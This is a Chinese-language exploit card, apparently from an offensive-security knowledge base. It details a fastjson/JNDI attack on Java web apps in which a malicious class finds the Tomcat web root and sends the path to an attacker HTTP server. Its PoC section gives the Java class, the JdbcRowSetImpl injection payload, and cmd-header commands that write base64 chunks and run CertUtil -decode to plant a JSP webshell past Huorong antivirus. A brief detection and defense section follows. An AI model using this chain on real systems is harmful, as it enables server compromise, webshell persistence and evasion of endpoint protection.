---
id: web-java-deserialization-jndi-malicious-class-tccl-webroot-exfil
title: JNDI 恶意类定位 Web 根：TCCL.getResource("").getPath() 取 webroot 后 HTTP 外带，配合 cmd 头执行与 CertUtil -decode 在 Windows 火绒环境落地 JSP
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: jndi-malicious-class-tccl-webroot-exfil
aliases:
- JNDI 获取 webroot
- ClassLoader.getResource("").getPath()
- 恶意类外带 web 路径
- fastjson JNDI 写静态资源
- CertUtil -decode 落地 JSP
- Windows 火绒 JNDI 免杀落地
tags:
- java
- jndi
- ldap
- fastjson
- malicious-class
- webroot
- classloader
- exfiltration
- windows
- av-evasion
- certutil
- webshell
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V831
  verified_at: '2026-11-15T21:15:34+08:00'
  notes: 已对照原文全文与33张图核对：图05 webpath 类 TCCL.getResource("").getPath() 拼 /?info= 外带、图06 python http.server 日志 GET /?info=C:/tomcat-8.5.69/webapps/login/... 与 fastjson JdbcRowSetImpl 触发报文、图09 type server.xml 取 docBase=...webapps\login_form、图07 echo base64 写 gs1.txt、图08 CertUtil -decode 生成 yijian.jsp，均与卡片一致；原文环境 Windows Tomcat 8.5.69+火绒。原文未给受影响版本区间，affected_versions 为空。--force 核对：卡片与既有 JNDI 远程 codebase、fastjson JdbcRowSet 入口、TCCL Filter 内存马、certutil 落 JSP 卡均为 related 而非同链（getResource("") 取 webroot 外带为该卡独有，全库仅此卡含 getResource("")），强制新增成立；原文中的 --force 仅为 hashcat -m 13100 -a 0 --force 的常规参数（该 Kerberoasting 段已按既有卡跳过），与本卡无关。未验证点：未复跑恶意类/LDAP；PoC 为按截图重写的核心逻辑，getPath() 去前导 / 的替换细节已注明简化。
---

## 一句话结论

JNDI（LDAP/RMI 远程 codebase）恶意类在目标 JVM 内执行时，可用 `Thread.currentThread().getContextClassLoader().getResource("").getPath()` 直接得到当前 Web 应用的物理根路径，再拼进攻击者 HTTP 服务的查询参数外带（如 `GET /?info=C:/tomcat-8.5.69/webapps/login_form/`）；拿到 webroot 后配合同一恶意类的自定义 `cmd` 头执行 `echo <base64> > x.txt` 分块写入，再用 `CertUtil -decode` 落成 JSP，可在 Windows + 火绒环境绕过常见下载/命令执行拦截完成 webshell 落地。

## 原理

- **JNDI 恶意类的执行上下文**：低版本 JDK 允许 JNDI 从远程 codebase 加载工厂类，恶意类在目标 JVM 初始化时执行构造器/静态块；此时线程上下文类加载器（TCCL）是 Web 应用的 `WebappClassLoader`，`getResource("")` 解析到应用类路径/Web 根（Tomcat 下通常是 `.../webapps/<app>/`），`getPath()` 给出可直接用于文件写入的物理路径。
- **为什么需要外带**：JNDI 注入通常没有命令回显，也无法在恶意类里直接看到业务响应；把 webroot 作为 GET 参数发往攻击者 HTTP 服务，攻击者只需看自己服务器的访问日志即可获得目标路径（原文用 `python3 -m http.server 443` 收到 `GET /?info=...`）。该路径是后续写静态资源/webshell 的前提。
- **为什么用恶意类完成**：远程类由攻击者编写，能直接调用 `System.getProperty("os.name")`/`os.arch` 选择载荷，也能读取自定义请求头（如 `cmd`）执行命令并决定外带内容；一个类即可完成「定位路径 + 执行命令 + 外带」，攻击流量集中在首次 JNDI 请求。
- **Windows 落地**：原文目标为 Tomcat 8.5.69（`webapps/login_form`），且主机有火绒，常见 `powershell`/`certutil -urlcache` 下载执行会被拦截。改为先用 `cmd: type ...\conf\server.xml` 读取 `docBase` 确认应用目录（或直接用上面的 webroot），再 `cmd: echo <base64> > ...\gs1.txt` 分块写入，最后 `cmd: CertUtil -decode ...\gs1.txt ...\yijian.jsp` 在 webroot 生成 JSP；CertUtil 的本地解码路径未被拦截，且不产生明显的下载进程链。
- **与 JNDI 已有链的区别**：`cmd` 头执行命令、远程 codebase 加载恶意类已被既有 JNDI 卡覆盖；本卡补充的是「恶意类内定位 webroot 并外带」这一盲打环境下的路径获取原语，以及 Windows AV 下用 echo(base64)+CertUtil -decode 落地 JSP 的组合。

## 触发条件

- 存在 JNDI 注入入口且可加载远程类（低版本 JDK 远程 codebase，或目标自带可用的 BeanFactory 链），原文入口为 fastjson `JdbcRowSetImpl`。
- 攻击者可同时提供 LDAP/RMI 服务与承载恶意 class 的 HTTP 服务，目标可回连（否则仍可用 DNS 外带变体）。
- 恶意类能读取到攻击者发往注入点的请求头（`cmd`），以携带要执行的命令。
- 目标为解包部署的 Web 应用（Tomcat `webapps/<app>`），Web 进程对应用目录有写权限；若为 fat jar 部署，`getResource("")` 得到的是 jar/临时目录，需改用其它路径获取方式。

## 利用步骤

1. 启动 LDAP/RMI 注入服务，Reference 指向 `http://<attacker>:443/webpath.class`；同时在 443 起 HTTP 服务承载 `webpath.class`。
2. 向 fastjson 入口提交 `{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://<attacker>:1389/webpath","autoCommit":true}`（或等价 JNDI 触发 payload），目标加载并实例化 `webpath`。
3. 查看攻击者 HTTP 日志，从 `GET /?info=<WEB_PATH>` 取得 webroot（原文得到 `C:/tomcat-8.5.69/webapps/login_form/`）。
4. 用同类的 `cmd` 头先 `type <webroot>/../conf/server.xml` 确认 `docBase` 与部署方式，必要时 `dir` 枚举目录。
5. 把 JSP 马 Base64 后分块：`cmd: echo <b64> > <webroot>\gs1.txt`（内容小可单次，大则多次追加）；再 `cmd: CertUtil -decode <webroot>\gs1.txt <webroot>\yijian.jsp`。
6. 访问 `http://<target>/<app>/yijian.jsp` 验证 webshell；后续可替换为内存马或静态资源回显。

## PoC

恶意类核心（原文 webpath.class 的关键逻辑，`getPath()` 后原文做了去掉开头 `/` 的处理）：

```java
public class webpath {
    public webpath() throws IOException {
        String WEB_PATH = Thread.currentThread().getContextClassLoader()
                .getResource("").getPath();
        String HOST = "http://<attacker>:443";
        URLConnection c = new URL(HOST + "/?info=" + WEB_PATH).openConnection();
        c.connect();
        c.getContent();
    }
}
```

注入与落地命令（原文请求头）：

```text
# fastjson JNDI 触发
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://<attacker>:1389/webpath","autoCommit":true}

# 恶意类读取的自定义命令头
cmd: type C:\apache-tomcat-8.5.69-windows-x64\apache-tomcat-8.5.69\conf\server.xml
cmd: echo <base64> > C:\apache-tomcat-8.5.69-windows-x64\apache-tomcat-8.5.69\webapps\login_form\gs1.txt
cmd: CertUtil -decode C:\apache-tomcat-8.5.69-windows-x64\apache-tomcat-8.5.69\webapps\login_form\gs1.txt C:\apache-tomcat-8.5.69-windows-x64\apache-tomcat-8.5.69\webapps\login_form\yijian.jsp
```

原文攻击者 HTTP 日志：`GET /?info=C:/tomcat-8.5.69/webapps/login_form/ 200`。

## 变体与关联

- 关联：[[web-java-deserialization-jndi-log4j2-login-rce]]（LDAP 远程 codebase 恶意类读取 `cmd` 头执行并回显，本卡复用该执行通道并补 webroot 定位）、[[web-java-deser-fastjson-jdbc-rowset]]（fastjson JNDI 触发入口）、[[web-java-deser-fastjson-cloudweb-updateuisetup-jdbcrowset-jndi]]（同类入口变体）。
- 关联：[[web-java-component-tomcat-webappclassloader-getresources-null-context]]（同为 TCCL 取容器对象，但目标是内存马注入而非 webroot 路径）。
- 变体：无法回连时把 webroot 用 DNS 查询外带；`getResource("")` 不可用时改用 `System.getProperty("catalina.base")`/`user.dir` 或从 `server.xml` 的 `docBase` 读取。
- 变体：落地方式可换为写静态 JS 回显、写 class 到 `WEB-INF/classes`（需重启/触发加载）或内存马；CertUtil -decode 也可换 `certutil -decodehex`。
- 边界：JDK 高版本禁用远程 codebase 且无本地工厂链时 JNDI 不成立；目标为 fat jar/只读 webroot 时路径外带无意义；EDR 若拦截 `CertUtil -decode` 或对 webroot 写入告警则需换手法。

## 检测与防御

- 检测：JNDI lookup 指向外部 LDAP/RMI/codebase；JVM 进程外连攻击者 HTTP 且 URL 参数含本地路径；`CertUtil -decode`/`-decodehex` 写 webroot、webroot 下出现 base64 文本与新增 JSP；fastjson 请求含 `JdbcRowSetImpl` 等 JNDI 触发类。
- 防御：升级 JDK（禁用远程 codebase）、升级/关闭 fastjson autotype 或加白名单；Tomcat 应用目录最小写权限、禁止运行时写 JSP；EDR 监控 certutil 解码与 webroot 写入；对出站 LDAP/RMI 与异常 HTTP 回连做限制。
